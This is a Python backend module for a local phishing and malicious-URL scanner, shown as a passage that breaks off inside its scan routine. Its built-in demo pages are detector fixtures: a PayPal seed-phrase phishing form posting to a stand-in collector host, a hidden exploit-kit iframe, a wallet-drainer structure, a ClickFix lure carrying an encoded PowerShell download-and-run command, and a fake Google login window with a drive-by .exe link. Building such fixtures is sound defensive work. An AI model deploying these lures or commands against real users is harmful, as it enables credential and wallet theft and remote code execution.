from __future__ import annotations

import asyncio
import datetime
import hmac
import http.cookies
import json
import mimetypes
import os
import secrets
import threading
import time
import urllib.parse
import uuid
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Optional

from backend.analyzers.dom_analyzer import analyze_dom
from backend.analyzers.js_analyzer import analyze_js
from backend.analyzers.scorer import compute_contextual_risk, compute_recommended_action
from backend.analyzers.url_analyzer import analyze_url
from backend.analyzers.web3_analyzer import analyze_web3
from backend.accelerators import get_accelerators_status
from backend.fetcher import is_aiodns_available, safe_fetch_page
from backend.headless import (
    HeadlessInspectResult,
    inspect_with_headless_browser,
    is_playwright_available,
    shutdown_headless_pool,
)
from backend.html_dom import parse_html_document
from backend.intel_feeds import intel_feeds
from backend.metrics import metrics_registry
from backend.models import CheckItem, CheckStatus, DemoScenario, Finding, NetworkInfo, ScanReport, ScanRequest
from backend.reputation import check_domain_reputation
from backend.storage import DATA_DIR, ScanStorage, build_cache_key, ensure_private_data_dir
from backend.unpacker import unpack_content
from backend.version import APP_VERSION

BASE_DIR = Path(__file__).resolve().parent.parent
WEB_DIR = BASE_DIR / "web_dashboard"
TOKEN_FILE = DATA_DIR / "scanner_token.txt"

MAX_CONCURRENT_SCANS = 8
SCAN_SEMAPHORE = threading.BoundedSemaphore(MAX_CONCURRENT_SCANS)

storage = ScanStorage()

ALLOWED_LOCAL_ORIGINS = {
    "http://127.0.0.1:8000",
    "http://localhost:8000",
}

ALLOWED_HOSTS = {
    "127.0.0.1:8000",
    "localhost:8000",
    "127.0.0.1",
    "localhost",
}

ALLOWED_CLIENT_IDS = {
    "web-dashboard",
    "chrome-extension-mv3",
}


def _write_token_atomic(token: str) -> None:
    """Атомарно записывает токен с правами 0600 с момента создания (исключает гонку CWE-377 TOCTOU)."""
    ensure_private_data_dir(DATA_DIR)
    tmp_path = DATA_DIR / f".scanner_token.{secrets.token_hex(6)}.tmp"
    fd = os.open(str(tmp_path), os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as fp:
            fp.write(token)
            fp.flush()
            os.fsync(fp.fileno())
        os.replace(str(tmp_path), str(TOKEN_FILE))
    except Exception:
        try:
            tmp_path.unlink(missing_ok=True)
        except OSError:
            pass
        raise


def _load_or_create_api_token() -> str:
    env_tok = os.environ.get("URL_CHECKER_API_TOKEN", "").strip()
    if env_tok:
        return env_tok
    ensure_private_data_dir(DATA_DIR)
    if TOKEN_FILE.is_file():
        existing = TOKEN_FILE.read_text(encoding="utf-8").strip()
        if len(existing) >= 32:
            try:
                os.chmod(TOKEN_FILE, 0o600)
            except OSError:
                pass
            return existing
    new_token = secrets.token_hex(24)
    _write_token_atomic(new_token)
    return new_token


API_TOKEN = _load_or_create_api_token()
SESSION_COOKIE_NAME = "url_checker_session"
SESSION_TTL_SECONDS = 12 * 3600  # 12 часов


class _SessionStore:
    """Хранилище серверных HttpOnly-сессий веб-панели (токен не хранится в localStorage)."""

    def __init__(self, max_sessions: int = 100) -> None:
        self._lock = threading.Lock()
        self._sessions: dict[str, float] = {}
        self._max_sessions = max_sessions

    def create(self) -> str:
        sid = secrets.token_urlsafe(32)
        exp = time.time() + SESSION_TTL_SECONDS
        with self._lock:
            self._prune_locked()
            if len(self._sessions) >= self._max_sessions:
                oldest = min(self._sessions, key=self._sessions.get)  # type: ignore[arg-type]
                self._sessions.pop(oldest, None)
            self._sessions[sid] = exp
        return sid

    def is_valid(self, sid: Optional[str]) -> bool:
        if not sid:
            return False
        now = time.time()
        with self._lock:
            exp = self._sessions.get(sid)
            if exp is None or exp < now:
                self._sessions.pop(sid, None)
                return False
            return True

    def revoke(self, sid: Optional[str]) -> None:
        if not sid:
            return
        with self._lock:
            self._sessions.pop(sid, None)

    def clear_all(self) -> None:
        with self._lock:
            self._sessions.clear()

    def _prune_locked(self) -> None:
        now = time.time()
        expired = [k for k, v in self._sessions.items() if v < now]
        for k in expired:
            self._sessions.pop(k, None)


class _AuthBruteForceGuard:
    """Ограничивает число неудачных попыток авторизации (с лимитом отслеживаемых IP против утечки памяти)."""

    def __init__(
        self,
        max_failures: int = 10,
        window_seconds: int = 60,
        lockout_seconds: int = 60,
        max_tracked_ips: int = 1000,
    ) -> None:
        self._lock = threading.Lock()
        self._max_failures = max_failures
        self._window = window_seconds
        self._lockout = lockout_seconds
        self._max_tracked_ips = max_tracked_ips
        self._failures: dict[str, deque[float]] = {}
        self._locked_until: dict[str, float] = {}

    def _evict_if_full_locked(self, now: float) -> None:
        if len(self._failures) >= self._max_tracked_ips:
            stale = [ip for ip, dq in self._failures.items() if not dq or (now - dq[-1]) > self._window]
            for ip in stale:
                self._failures.pop(ip, None)
            while len(self._failures) >= self._max_tracked_ips:
                self._failures.pop(next(iter(self._failures)), None)
        if len(self._locked_until) >= self._max_tracked_ips:
            expired = [ip for ip, until in self._locked_until.items() if until <= now]
            for ip in expired:
                self._locked_until.pop(ip, None)
            while len(self._locked_until) >= self._max_tracked_ips:
                self._locked_until.pop(next(iter(self._locked_until)), None)

    def is_locked_out(self, client_ip: str) -> bool:
        now = time.time()
        with self._lock:
            until = self._locked_until.get(client_ip, 0.0)
            if until > now:
                return True
            if until:
                self._locked_until.pop(client_ip, None)
            return False

    def record_failure(self, client_ip: str) -> None:
        now = time.time()
        with self._lock:
            self._evict_if_full_locked(now)
            q = self._failures.setdefault(client_ip, deque())
            q.append(now)
            while q and (now - q[0]) > self._window:
                q.popleft()
            if len(q) >= self._max_failures:
                self._locked_until[client_ip] = now + self._lockout
                q.clear()

    def reset(self, client_ip: str) -> None:
        with self._lock:
            self._failures.pop(client_ip, None)
            self._locked_until.pop(client_ip, None)


session_store = _SessionStore()
auth_brute_force_guard = _AuthBruteForceGuard()


def rotate_api_token() -> str:
    """Атомарно перевыпускает API_TOKEN (chmod 0600) и сбрасывает все старые сессии."""
    global API_TOKEN
    new_token = secrets.token_hex(24)
    _write_token_atomic(new_token)
    API_TOKEN = new_token
    session_store.clear_all()
    return new_token


def extract_session_cookie(cookie_header: Optional[str]) -> Optional[str]:
    if not cookie_header:
        return None
    jar = http.cookies.SimpleCookie()
    try:
        jar.load(cookie_header)
        morsel = jar.get(SESSION_COOKIE_NAME)
        return morsel.value if morsel else None
    except Exception:
        return None

_BG_LOOP = asyncio.new_event_loop()


def _start_bg_loop(loop: asyncio.AbstractEventLoop) -> None:
    asyncio.set_event_loop(loop)
    loop.run_forever()


_BG_THREAD = threading.Thread(target=_start_bg_loop, args=(_BG_LOOP,), daemon=True)
_BG_THREAD.start()


def run_async_task(coro, timeout: float = 15.0):
    future = asyncio.run_coroutine_threadsafe(coro, _BG_LOOP)
    try:
        return future.result(timeout=timeout)
    except TimeoutError:
        future.cancel()
        raise


def is_allowed_host(host_header: Optional[str]) -> bool:
    """Защита от DNS Rebinding: проверяет, что заголовок Host строго локальный."""
    if not host_header:
        return False
    return host_header.strip().lower() in ALLOWED_HOSTS


def is_allowed_origin(origin: Optional[str]) -> bool:
    """
    Разрешает только веб-панель (http://127.0.0.1:8000, http://localhost:8000)
    и браузерные расширения (chrome-extension://, moz-extension://).
    Origin: null и любые внешние домены блокируются.
    """
    if not origin:
        return True
    orig = origin.strip()
    if orig.lower() == "null":
        return False
    return (
        orig in ALLOWED_LOCAL_ORIGINS
        or orig.startswith("chrome-extension://")
        or orig.startswith("moz-extension://")
    )


def verify_api_request_security(
    path: str,
    method: str,
    host_header: Optional[str],
    origin_header: Optional[str],
    sec_fetch_site: Optional[str],
    client_header: Optional[str],
    token_header: Optional[str],
    cookie_header: Optional[str] = None,
    client_ip: str = "127.0.0.1",
) -> tuple[bool, int, str]:
    """
    Многоуровневая защита локального API (v3.2):
    1. Проверка заголовка Host (защита от DNS Rebinding).
    2. Проверка заголовка Origin (блокировка Origin: null и внешних сайтов).
    3. Проверка Sec-Fetch-Site (блокировка cross-site запросов от обычных веб-страниц).
    4. Защита от подбора токена (brute-force lockout -> 429).
    5. Авторизация по X-Scanner-Token (расширение/CLI) ИЛИ HttpOnly SameSite=Strict cookie (веб-панель).
    """
    if not is_allowed_host(host_header):
        return False, 403, "Заголовок Host заблокирован защитой от DNS Rebinding."

    if not is_allowed_origin(origin_header):
        return False, 403, f"Origin '{origin_header}' заблокирован политикой безопасности."

    is_extension_origin = bool(
        origin_header
        and (
            origin_header.startswith("chrome-extension://")
            or origin_header.startswith("moz-extension://")
        )
    )

    sec_site_low = (sec_fetch_site or "").lower()
    if sec_site_low in {"cross-site", "same-site"} and not is_extension_origin:
        return (
            False,
            403,
            f"Запросы с Sec-Fetch-Site='{sec_fetch_site}' (включая другие локальные порты) запрещены.",
        )

    if path == "/api/v1/auth-bootstrap":
        if os.environ.get("URL_CHECKER_DISABLE_BOOTSTRAP", "1") == "1":
            return (
                False,
                403,
                "Автоматическая выдача токена отключена по умолчанию (URL_CHECKER_DISABLE_BOOTSTRAP=1). "
                "Используйте токен из консоли или файла data/scanner_token.txt.",
            )
        if client_header not in ALLOWED_CLIENT_IDS:
            return False, 403, "Отсутствует обязательный заголовок X-Scanner-Client."
        return True, 200, "OK"

    if path in {"/api/v1/auth/login", "/api/v1/auth/logout"}:
        if client_header != "web-dashboard":
            return False, 403, "Запросы login/logout требуют заголовок X-Scanner-Client: web-dashboard."
        return True, 200, "OK"

    if path == "/api/v1/auth/status":
        return True, 200, "OK"

    protected_api = (
        path == "/api/v1/scan"
        or path == "/api/v1/history"
        or path == "/api/v1/metrics"
        or path == "/api/v1/auth/rotate-token"
        or (path.startswith("/api/v1/scan/") and method != "OPTIONS")
    )
    if protected_api:
        if auth_brute_force_guard.is_locked_out(client_ip):
            return False, 429, "Слишком много неудачных попыток авторизации. Повторите через 60 секунд."

        has_valid_token = bool(token_header and hmac.compare_digest(token_header.strip(), API_TOKEN))
        session_id = extract_session_cookie(cookie_header)
        # Авторизация через HttpOnly cookie требует обязательного кастомного заголовка X-Scanner-Client
        # (защита от CSRF и атак с соседних локальных портов RFC 6265bis)
        has_valid_cookie = (
            session_store.is_valid(session_id)
            and client_header == "web-dashboard"
            and not is_extension_origin
        )

        if not (has_valid_token or has_valid_cookie):
            auth_brute_force_guard.record_failure(client_ip)
            return False, 401, "Недействительный или отсутствующий токен X-Scanner-Token (либо неактивная сессия)."

        auth_brute_force_guard.reset(client_ip)

    return True, 200, "OK"


def _normalize_url(raw_url: str) -> str:
    u = raw_url.strip()
    if not u:
        return u
    low = u.lower()
    if low.startswith(("http://", "https://", "data:", "javascript:", "vbscript:", "mailto:", "tel:", "sms:")):
        return u
    return "https://" + u


# =====================================================================
# Встроенные безопасные демо-страницы (/demo/*)
# =====================================================================

DEMO_PAGES: dict[str, str] = {
    "/demo/phishing-telegram": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>PayPal Security Center — Подтверждение аккаунта</title>
</head>
<body oncontextmenu="return false">
  <h2>PayPal Account Verification</h2>
  <p>Ваш аккаунт временно ограничен. Введите пароль и секретную фразу восстановления (12 words seed phrase):</p>
  <form action="http://198.51.100.42/collect.php" method="POST">
    <input type="email" name="email" placeholder="Email">
    <input type="password" name="password" placeholder="Пароль от аккаунта">
    <textarea name="recovery_phrase" placeholder="Введите 12 words recovery phrase"></textarea>
    <button type="submit">Подтвердить</button>
  </form>
  <iframe src="https://evil-exploit-kit.xyz/silent-loader.html" width="0" height="0" style="display:none;"></iframe>
  <script>
    const DEMO_TG_ENDPOINT = "https://api.tele" + "gram.org/bot691234567:AAH_DemoFakeTokenForScannerTest99/sendMessage";
    console.log("Demo simulation loaded:", DEMO_TG_ENDPOINT);
  </script>
</body>
</html>""",
    "/demo/crypto-drainer": """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Uniswap V4 Exclusive Token Claim</title>
</head>
<body>
  <h1>Claim Your $UNI Governance Reward</h1>
  <button id="claimBtn">Connect Wallet & Claim</button>
  <script>
    var _0x4f2a = ['\\x65\\x74\\x68\\x5f\\x73\\x69\\x67\\x6e', 'setApprovalForAll', 'PermitSingle', '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff', 'request'];
    async function simulateDrainerPreview() {
      if (window["ethereum"]) {
        const allowance = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";
        const payload = {
          method: "eth_" + "sign",
          contractCall: "setApprovalForAll(0x000000000022D473030F116dDEE9F6B43aC78BA3, true)",
          typedData: "signTypedData_v4 -> PermitSingle"
        };
        console.log("Simulated drainer structure (not executed):", allowance, payload);
      }
    }
  </script>
</body>
</html>""",
    "/demo/clickfix-captcha": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>Cloudflare Security Check — Verify You Are Human</title>
</head>
<body>
  <div class="captcha-box">
    <h2>Подтвердите, что вы не робот</h2>
    <p>Нажмите клавиши <b>Win + R</b>, затем <b>Ctrl + V</b> и <b>Enter</b> для завершения проверки браузера.</p>
  </div>
  <script>
    function prepareFakeVerificationCommand() {
      const cmd = "powershell.exe -w hidden -NoProfile -EncodedCommand SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCdodHRwOi8vZGVtby5sb2NhbCcp";
      if (false) {
        navigator.clipboard.writeText(cmd);
        document.execCommand('copy');
      }
    }
  </script>
</body>
</html>""",
    "/demo/bitb-oauth": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <title>Steam Community Gift Card Portal</title>
</head>
<body>
  <div class="fake-browser-window">
    <div class="fake-titlebar">Google — Вход в аккаунт</div>
    <div class="fake-url-bar">🔒 https://accounts.google.com/v3/signin/identifier?flowName=GlifWebSignIn</div>
    <form action="http://untrusted-collector.top/grab" method="POST">
      <input type="password" name="google_pass" placeholder="Введите пароль Google">
    </form>
  </div>
  <script>
    function triggerDemoDriveBy() {
      const encodedHtml = window["at" + "ob"]("PGlucHV0IHR5cGU9InBhc3N3b3JkIiBuYW1lPSJzZWNyZXQiPg==");
      const a = document.createElement('a');
      a.href = "https://cdn-mirror.xyz/CriticalSecurityPatch_v2.exe";
      a.download = "CriticalSecurityPatch_v2.exe";
      document.documentElement.requestFullscreen();
    }
  </script>
</body>
</html>""",
    "/demo/safe-page": """<!DOCTYPE html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Демо-стенд для проверки ссылок (ПКМ -> URL Checker)</title>
  <style>
    body { font-family: system-ui, -apple-system, sans-serif; max-width: 820px; margin: 40px auto; padding: 0 20px; background: #0f172a; color: #f8fafc; line-height: 1.6; }
    .card { background: #1e293b; border: 1px solid #334155; border-radius: 12px; padding: 20px; margin-bottom: 16px; }
    a { color: #38bdf8; font-weight: 600; text-decoration: none; }
    a:hover { text-decoration: underline; }
    .badge { display: inline-block; padding: 2px 8px; border-radius: 99px; font-size: 12px; font-weight: 700; margin-left: 8px; }
    .crit { background: #7f1d1d; color: #fecaca; }
    .safe { background: #14532d; color: #bbf7d0; }
  </style>
</head>
<body>
  <h1>🛡️ Тестовый полигон ссылок URL Checker</h1>
  <p>Нажмите <b>правой кнопкой мыши (ПКМ)</b> по любой из ссылок ниже и выберите пункт <b>«🔍 Проверить ссылку в URL Checker»</b> из контекстного меню расширения, чтобы увидеть мгновенный вердикт прямо на странице:</p>

  <div class="card">
    <h3>1. Фишинг PayPal с эксфильтрацией в Telegram <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/phishing-telegram">http://127.0.0.1:8000/demo/phishing-telegram</a></p>
  </div>

  <div class="card">
    <h3>2. Web3 Криптодрейнер (Approval + Permit2) <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/crypto-drainer">http://127.0.0.1:8000/demo/crypto-drainer</a></p>
  </div>

  <div class="card">
    <h3>3. ClickFix / Fake Cloudflare Captcha <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/clickfix-captcha">http://127.0.0.1:8000/demo/clickfix-captcha</a></p>
  </div>

  <div class="card">
    <h3>4. Browser-in-the-Browser (BitB) + Автозагрузка <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/bitb-oauth">http://127.0.0.1:8000/demo/bitb-oauth</a></p>
  </div>

  <div class="card">
    <h3>5. SSRF-атака через HTTP 302 редирект на 169.254.169.254 <span class="badge crit">CRITICAL</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/ssrf-redirect">http://127.0.0.1:8000/demo/ssrf-redirect</a></p>
  </div>

  <div class="card">
    <h3>6. Контрольная чистая страница <span class="badge safe">SAFE</span></h3>
    <p><a href="http://127.0.0.1:8000/demo/safe-page">http://127.0.0.1:8000/demo/safe-page</a></p>
  </div>

  <p><a href="/">← Вернуться в главную Веб-панель URL Checker</a></p>
</body>
</html>""",
}


def resolve_demo_html(path: str) -> Optional[str]:
    return DEMO_PAGES.get(path.rstrip("/") if path != "/" else path)


def get_demo_scenarios_list() -> list[DemoScenario]:
    return [
        DemoScenario(
            id="phishing-telegram",
            title="Фишинг PayPal + Telegram Exfil",
            category="Credential Phishing",
            url="http://127.0.0.1:8000/demo/phishing-telegram",
            description="Имитация бренда PayPal, форма перехвата пароля и seed-фразы, скрытый iframe и эксфильтрация в Telegram (разбитая конкатенацией).",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="crypto-drainer",
            title="Web3 Airdrop Криптодрейнер",
            category="Web3 / Drainer",
            url="http://127.0.0.1:8000/demo/crypto-drainer",
            description="Обфусцированный скрипт (_0x), window['ethereum'], 'eth_'+'sign', setApprovalForAll и Permit2.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="clickfix-captcha",
            title="ClickFix / Fake Cloudflare Captcha",
            category="Pastejacking Exploit",
            url="http://127.0.0.1:8000/demo/clickfix-captcha",
            description="Фейковая проверка 'Verify you are human', тайно копирующая вредоносную команду PowerShell (-EncodedCommand) в буфер обмена.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="bitb-oauth",
            title="BitB OAuth + Drive-by Download",
            category="Browser-in-the-Browser",
            url="http://127.0.0.1:8000/demo/bitb-oauth",
            description="Поддельное окно авторизации Google OAuth внутри DOM, window['at'+'ob'] и автоматическая Drive-by загрузка .exe файла.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="ssrf-redirect",
            title="HTTP 302 SSRF Redirect (169.254.169.254)",
            category="SSRF Redirect Guard",
            url="http://127.0.0.1:8000/demo/ssrf-redirect",
            description="Живая проверка перехвата HTTP 302 редиректа во внутреннюю метадата-сеть 169.254.169.254.",
            expected_verdict="CRITICAL",
        ),
        DemoScenario(
            id="safe-page",
            title="Контрольная безопасная страница",
            category="Safe Baseline",
            url="http://127.0.0.1:8000/demo/safe-page",
            description="Безопасная тестовая страница со списком ссылок для проверки ПКМ через браузерное расширение.",
            expected_verdict="SAFE",
        ),
    ]


def _merge_headless_result(fetch_res, hl_res: HeadlessInspectResult, extra_findings: list[Finding]) -> None:
    """Объединяет DOM, динамически созданные скрипты и runtime-улики 2-го этапа Playwright."""
    if hl_res.findings:
        extra_findings.extend(hl_res.findings)

    if hl_res.rendered_html:
        fetch_res.html_text = (fetch_res.html_text + "\n" + hl_res.rendered_html).strip()
        rendered_doc = parse_html_document(hl_res.rendered_html)
        for sc in rendered_doc.find_all("script"):
            sc_txt = sc.get_text(" ", strip=True)
            if sc_txt and sc_txt not in fetch_res.inline_scripts:
                fetch_res.inline_scripts.append(sc_txt)
        for node in rendered_doc.find_all({"a", "body", "button", "div", "form", "img", "input", "svg"}):
            for attr_name, attr_val in node.attrs.items():
                val = attr_val.strip()
                if not val:
                    continue
                if attr_name.startswith("on"):
                    snippet = f"{attr_name}={val}"
                    if snippet not in fetch_res.inline_scripts:
                        fetch_res.inline_scripts.append(snippet)
                elif attr_name in {"href", "src", "action"} and val.lower().startswith("javascript:"):
                    if val not in fetch_res.inline_scripts:
                        fetch_res.inline_scripts.append(val)

    for dyn_sc in hl_res.dynamic_scripts:
        if dyn_sc and dyn_sc not in fetch_res.inline_scripts:
            fetch_res.inline_scripts.append(dyn_sc)


def _run_content_analyzers(normalized_target: str, fetch_res, url_res):
    all_scripts = [*fetch_res.inline_scripts, *fetch_res.external_scripts_content]

    unpack_res = unpack_content(
        raw_url=normalized_target,
        html_text=fetch_res.html_text,
        scripts_text=all_scripts,
    )

    dom_res = analyze_dom(
        final_url=fetch_res.final_url,
        html_text=fetch_res.html_text,
        unpacked_fragments=unpack_res.unpacked_fragments,
        all_scripts_text=all_scripts,
        is_trusted_domain=url_res.is_trusted_domain,
        normalized_scripts=unpack_res.normalized_scripts,
        normalized_html=unpack_res.normalized_html,
    )
    dom_res.stats.external_scripts_total = len(fetch_res.external_script_urls)
    dom_res.stats.external_scripts_scanned = len(fetch_res.external_scripts_content)

    js_res = analyze_js(
        html_text=fetch_res.html_text,
        scripts_list=all_scripts,
        unpacked_fragments=unpack_res.unpacked_fragments,
        is_trusted_domain=url_res.is_trusted_domain,
        normalized_scripts=unpack_res.normalized_scripts,
        norm_techniques=unpack_res.techniques_detected,
    )

    web3_res = analyze_web3(
        html_text=fetch_res.html_text,
        scripts_list=all_scripts,
        unpacked_fragments=unpack_res.unpacked_fragments,
        is_trusted_domain=url_res.is_trusted_domain,
        final_host=urllib.parse.urlsplit(fetch_res.final_url).hostname or "",
        normalized_scripts=unpack_res.normalized_scripts,
    )
    return all_scripts, unpack_res, dom_res, js_res, web3_res


def _status_from_findings(items: list[Finding]) -> tuple[CheckStatus, str]:
    if not items:
        return "pass", ""
    severities = {f.severity for f in items}
    top_title = items[0].title
    if severities & {"critical", "high"}:
        return "fail", top_title
    return "warn", top_title


def _build_scan_checks(
    *,
    req: ScanRequest,
    fetch_res,
    rep_res,
    url_res,
    dom_res,
    js_res,
    web3_res,
    unpack_res,
    all_scripts: list[str],
    headless_executed: bool,
    headless_findings: list[Finding],
    is_non_web_action_scheme: bool,
    sorted_findings: Optional[list[Finding]] = None,
) -> list[CheckItem]:
    checks: list[CheckItem] = []
    final_by_id = {f.id: f for f in (sorted_findings or [])}

    # 1. Онлайн-сервисы и базы угроз (из reputation.py)
    rep_checks = [c for c in rep_res.checks if c.group == "reputation"]
    checks.extend(rep_checks)

    # 2. Сеть и домен: SSL/HTTPS, Возраст домена (RDAP), Редиректы и SSRF
    final_scheme = urllib.parse.urlsplit(fetch_res.final_url or req.url).scheme.lower()
    if fetch_res.ssl_valid is True:
        ssl_detail = (
            f"Действительный HTTPS-сертификат (возраст: {fetch_res.ssl_cert_age_hours} ч.)"
            if fetch_res.ssl_cert_age_hours is not None
            else "Действительный HTTPS-сертификат"
        )
        checks.append(CheckItem(id="ssl_tls", label="SSL / HTTPS", status="pass", group="network", detail=ssl_detail))
    elif fetch_res.ssl_valid is False:
        checks.append(
            CheckItem(
                id="ssl_tls",
                label="SSL / HTTPS",
                status="fail",
                group="network",
                detail=fetch_res.ssl_error or "Ошибка проверки SSL-сертификата",
            )
        )
    elif final_scheme == "http":
        checks.append(
            CheckItem(
                id="ssl_tls",
                label="SSL / HTTPS",
                status="warn",
                group="network",
                detail="Незашифрованное соединение HTTP",
            )
        )
    else:
        checks.append(
            CheckItem(
                id="ssl_tls",
                label="SSL / HTTPS",
                status="skipped",
                group="network",
                detail="SSL не применим или соединение не устанавливалось",
            )
        )

    for c in rep_res.checks:
        if c.group == "network":
            checks.append(c)

    network_url_findings = [f for f in url_res.findings if f.category == "network"]
    if fetch_res.ssrf_redirect_blocked:
        checks.append(
            CheckItem(
                id="ssrf_redirects",
                label="Редиректы и SSRF",
                status="fail",
                group="network",
                detail="Заблокирован опасный редирект во внутреннюю сеть (SSRF)",
            )
        )
    elif fetch_res.direct_malware_download:
        checks.append(
            CheckItem(
                id="ssrf_redirects",
                label="Редиректы и SSRF",
                status="fail",
                group="network",
                detail="Прямая загрузка потенциально опасного файла",
            )
        )
    elif network_url_findings:
        st, title = _status_from_findings(network_url_findings)
        checks.append(CheckItem(id="ssrf_redirects", label="Редиректы и SSRF", status=st, group="network", detail=title))
    elif req.skip_network_fetch or is_non_web_action_scheme:
        checks.append(
            CheckItem(
                id="ssrf_redirects",
                label="Редиректы и SSRF",
                status="skipped",
                group="network",
                detail="Сетевой переход не выполнялся",
            )
        )
    elif fetch_res.error:
        checks.append(
            CheckItem(
                id="ssrf_redirects",
                label="Редиректы и SSRF",
                status="skipped",
                group="network",
                detail=f"Загрузка не завершена: {fetch_res.error[:80]}",
            )
        )
    else:
        hops = max(0, len(fetch_res.redirect_chain) - 1)
        checks.append(
            CheckItem(
                id="ssrf_redirects",
                label="Редиректы и SSRF",
                status="pass",
                group="network",
                detail=f"Безопасный маршрут (переходов: {hops})",
            )
        )

    # 3. Эвристика URL и анализ содержимого
    url_spoof_findings = [
        final_by_id.get(f.id, f) for f in url_res.findings if f.category != "network"
    ]
    if url_spoof_findings:
        st, title = _status_from_findings(url_spoof_findings)
        checks.append(CheckItem(id="url_heuristics", label="Структура URL", status=st, group="content", detail=title))
    else:
        checks.append(
            CheckItem(
                id="url_heuristics",
                label="Структура URL",
                status="pass",
                group="content",
                detail="Признаков подмены домена и спуфинга нет",
            )
        )

    content_inspected = bool(fetch_res.html_text.strip() or unpack_res.unpacked_fragments or all_scripts)

    if not content_inspected and (fetch_res.error or req.skip_network_fetch or is_non_web_action_scheme):
        skip_msg = (
            "Одноразовая ссылка — содержимое не загружалось"
            if req.skip_network_fetch
            else ("Не веб-страница" if is_non_web_action_scheme else "HTML-содержимое страницы не получено")
        )
        checks.append(CheckItem(id="dom_phishing", label="DOM и формы", status="skipped", group="content", detail=skip_msg))
        checks.append(CheckItem(id="js_exploit", label="JS и скрипты", status="skipped", group="content", detail=skip_msg))
        checks.append(CheckItem(id="web3_drainer", label="Web3-дрейнеры", status="skipped", group="content", detail=skip_msg))
    else:
        dom_findings_resolved = [final_by_id.get(f.id, f) for f in dom_res.findings]
        if "DOM_QUISHING_OR_IMAGE_LURE" in final_by_id and not any(
            f.id == "DOM_QUISHING_OR_IMAGE_LURE" for f in dom_findings_resolved
        ):
            dom_findings_resolved.append(final_by_id["DOM_QUISHING_OR_IMAGE_LURE"])
        if dom_findings_resolved:
            st, title = _status_from_findings(dom_findings_resolved)
            checks.append(CheckItem(id="dom_phishing", label="DOM и формы", status=st, group="content", detail=title))
        else:
            checks.append(
                CheckItem(
                    id="dom_phishing",
                    label="DOM и формы",
                    status="pass",
                    group="content",
                    detail="Фишинговых форм и скрытых фреймов нет",
                )
            )

        if js_res.findings:
            st, title = _status_from_findings(js_res.findings)
            checks.append(CheckItem(id="js_exploit", label="JS и скрипты", status=st, group="content", detail=title))
        else:
            checks.append(
                CheckItem(
                    id="js_exploit",
                    label="JS и скрипты",
                    status="pass",
                    group="content",
                    detail=f"Проверено скриптов: {len(all_scripts)}, угроз нет",
                )
            )

        if web3_res.findings:
            st, title = _status_from_findings(web3_res.findings)
            checks.append(CheckItem(id="web3_drainer", label="Web3-дрейнеры", status=st, group="content", detail=title))
        else:
            checks.append(
                CheckItem(
                    id="web3_drainer",
                    label="Web3-дрейнеры",
                    status="pass",
                    group="content",
                    detail="Признаков крипто-дрейнеров не найдено",
                )
            )

    if headless_executed:
        if headless_findings:
            st, title = _status_from_findings(headless_findings)
            checks.append(CheckItem(id="headless_sandbox", label="Песочница Chromium", status=st, group="content", detail=title))
        else:
            checks.append(
                CheckItem(
                    id="headless_sandbox",
                    label="Песочница Chromium",
                    status="pass",
                    group="content",
                    detail="Динамический рендеринг в Chromium без угроз",
                )
            )
    else:
        checks.append(
            CheckItem(
                id="headless_sandbox",
                label="Песочница Chromium",
                status="skipped",
                group="content",
                detail="Запускается в глубоком режиме или при обфускации JS",
            )
        )

    return checks


async def execute_scan(req: ScanRequest, hop_fetcher=None) -> ScanReport:
    started = time.perf_counter()
    normalized_target = _normalize_url(req.url)
    cache_key = build_cache_key(
        normalized_target,
        req.rendered_html,
        scan_external_scripts=req.scan_external_scripts,
        enable_reputation=req.enable_reputation,
        enable_headless=req.enable_headless,
    )

    if not req.force_rescan:
        cached = storage.get_cached_report(cache_key)
        if cached:
            cached.duration_ms = int((time.perf_counter() - started) * 1000)
            metrics_registry.record_scan(cached)
            return cached

    fetch_res = await safe_fetch_page(
        target_url=normalized_target,
        rendered_html=req.rendered_html,
        scan_external_scripts=req.scan_external_scripts,
        internal_demo_resolver=resolve_demo_html,
        hop_fetcher=hop_fetcher,
        skip_network_fetch=req.skip_network_fetch,
    )

    extra_findings: list[Finding] = []
    headless_already_ran = False
    headless_executed = False
    headless_findings: list[Finding] = []

    # Опциональный 2-й этап: запуск Headless-песочницы (Playwright), если явно запрошен enable_headless
    if req.enable_headless and not fetch_res.error:
        headless_res = await inspect_with_headless_browser(fetch_res.final_url)
        headless_already_ran = True
        if headless_res.executed:
            headless_executed = True
            headless_findings.extend(headless_res.findings)
            _merge_headless_result(fetch_res, headless_res, extra_findings)

    # Проверка автообновляемых баз угроз (OpenPhish / URLhaus), возраста домена (RDAP) и GSB
    rep_res = await check_domain_reputation(
        final_url=fetch_res.final_url,
        enable_network_reputation=req.enable_reputation,
        simulated_domain_age_days=req.simulated_domain_age_days,
        target_url=normalized_target,
    )
    extra_findings.extend(rep_res.findings)

    url_res = analyze_url(
        target_url=normalized_target,
        final_url=fetch_res.final_url,
        redirect_chain=fetch_res.redirect_chain,
        tls_san_domains=fetch_res.ssl_cert_san_domains if fetch_res.ssl_valid is True else None,
    )

    all_scripts, unpack_res, dom_res, js_res, web3_res = _run_content_analyzers(
        normalized_target,
